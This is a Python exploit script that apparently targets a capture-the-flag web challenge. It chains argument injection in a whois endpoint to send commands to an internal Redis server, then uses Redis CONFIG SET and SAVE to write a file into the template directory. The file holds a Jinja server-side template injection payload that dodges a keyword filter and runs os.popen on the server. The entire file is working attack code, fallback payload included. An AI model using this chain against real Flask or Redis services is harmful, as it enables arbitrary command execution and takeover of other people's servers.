import requests
import time

BASE = "http://f24aa0026ac94652ac0945c56c52cc130.chal2.teagod.tech:8003"

def redis(cmd):
    print(f"\n[REDIS] {cmd[:180]}{'...' if len(cmd) > 180 else ''}")
    r = requests.post(
        BASE + "/api/whois",
        data={"domain": f"-h 127.0.0.1 -p 6379 {cmd}"},
        timeout=10,
    )
    print(r.text[:1200])
    return r.text

def write_tpl(payload, name="pwn"):
    print("\n[PAYLOAD]")
    print(payload)
    print("[HAS space ?]", " " in payload)
    print("[HAS _ ?]", "_" in payload)
    print("[HAS ' ?]", "'" in payload)
    print("[HAS \" ?]", '"' in payload)
    print("[HAS eval ?]", "eval" in payload)
    print("[HAS globals ?]", "globals" in payload)
    print("[HAS import ?]", "import" in payload)
    print("[HAS popen ?]", "popen" in payload)

    redis("CONFIG SET dir /app/tpl")
    redis(f"CONFIG SET dbfilename {name}.tpl")
    redis("CONFIG SET rdbcompression no")
    redis(f"SET x {payload}")
    redis("SAVE")
    time.sleep(0.5)

def render(name="pwn", params=None):
    params = params or {}
    params["tpl"] = name
    r = requests.get(BASE + "/render", params=params, timeout=10)
    print("\n[RENDER URL]")
    print(r.url)
    print("\n[RENDER OUTPUT]")
    print(r.text)
    return r.text

# 1. Confirm request.args is visible inside template
write_tpl("{{request.args.a}}", "pwn")
render("pwn", {"a": "HELLO_FROM_ARGS"})

# 2. Main payload for Flask/Jinja where __builtins__ is a module.
# Equivalent to:
# request.application.__globals__['__builtins__'].__import__('os').popen('/flag').read()
#
# But all dangerous strings are supplied via /render query params, not via /api/whois.
payload_module = "{{((((request.application|attr(request.args.g)).get(request.args.b)|attr(request.args.i))(request.args.o))|attr(request.args.p))(request.args.f)|attr(request.args.r)()}}"

write_tpl(payload_module, "pwn")
out = render("pwn", {
    "g": "__globals__",
    "b": "__builtins__",
    "i": "__import__",
    "o": "os",
    "p": "popen",
    "f": "/flag",
    "r": "read",
})

# 3. Fallback if __builtins__ is a dict.
payload_dict = "{{(((request.application|attr(request.args.g)).get(request.args.b).get(request.args.i)(request.args.o))|attr(request.args.p))(request.args.f)|attr(request.args.r)()}}"

if "template error" in out.lower() or "undefined" in out.lower():
    write_tpl(payload_dict, "pwn")
    render("pwn", {
        "g": "__globals__",
        "b": "__builtins__",
        "i": "__import__",
        "o": "os",
        "p": "popen",
        "f": "/flag",
        "r": "read",
    })